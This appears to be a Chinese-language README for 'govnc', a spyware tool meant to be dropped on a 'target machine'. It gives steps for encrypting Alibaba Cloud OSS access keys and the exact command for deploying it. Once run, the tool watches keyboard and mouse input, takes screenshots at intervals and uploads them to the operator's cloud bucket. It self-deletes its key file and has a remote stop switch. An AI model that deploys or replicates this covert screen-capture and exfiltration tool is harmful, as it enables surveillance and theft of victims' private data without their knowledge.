# govnc 修正版

## 获取阿里云oss ak sk

使用RAM用户分配aksk，仅配置云存储权限，记录aksk，bucketname，endpoint



## 加密ak sk 

运行encrypt 加密 阿里云 ak sk，输出如下内容和密钥文件1.txt：

xrd@xyz encrypt % go run main.go bucketname ak sk endpoint 

加密后的参数:
OcqG+MKwELqbIvPlPDzCo3MuHlEGl8SOBXbOcRYE3mvzwcbXq+2lBOuNpQtEg3O+rxXG1vxD4fGQmN7V5YvSJFNxjST5MY00QgHRJwrfprrSaZv+syzN2zi4LZT2BNT8U2rgaSer5sZxrQ==

使用方法:
./govnc -o "OcqG+MKwELqbIvPlPDzCo3MuHlEGl8SOBXbOcRYE3mvzwcbXq+2lBOuNpQtEg3O+rxXG1vxD4fGQmN7V5YvSJFNxjST5MY00QgHRJwrfprrSaZv+syzN2zi4LZT2BNT8U2rgaSer5sZxrQ==" -s 10

## 执行


将1.txt 和 govnc.exe 放置目标机器执行上面命令即可

./govnc -o "OcqG+MKwELqbIvPlPDzCo3MuHlEGl8SOBXbOcRYE3mvzwcbXq+2lBOuNpQtEg3O+rxXG1vxD4fGQmN7V5YvSJFNxjST5MY00QgHRJwrfprrSaZv+syzN2zi4LZT2BNT8U2rgaSer5sZxrQ==" -s 10



运行后会执行如下操作：

- 监听键盘、鼠标输入，进行屏幕截图
- 每隔10s，进行屏幕截图
- 对比屏幕截图和上一次的大小，如不同，上传oss
- 每隔30分钟，获取wxapistatus.txt，当获取失败或值为false时，停止运行程序

可用oss浏览器查看，会在当前bucket中，按主机名生成文件夹，存储屏幕截图

![CleanShot2024-12-20at16.54.31@2x](./assets/CleanShot2024-12-20at16.54.31@2x.png)

## 删除

- 1.txt 会自删除，如未删除成功，请手动删除(防止aksk泄露)

- oss中需添加wxapistatus.txt （wxapistatus.txt 不存在或内容为false 时，会触发自动停止机制）
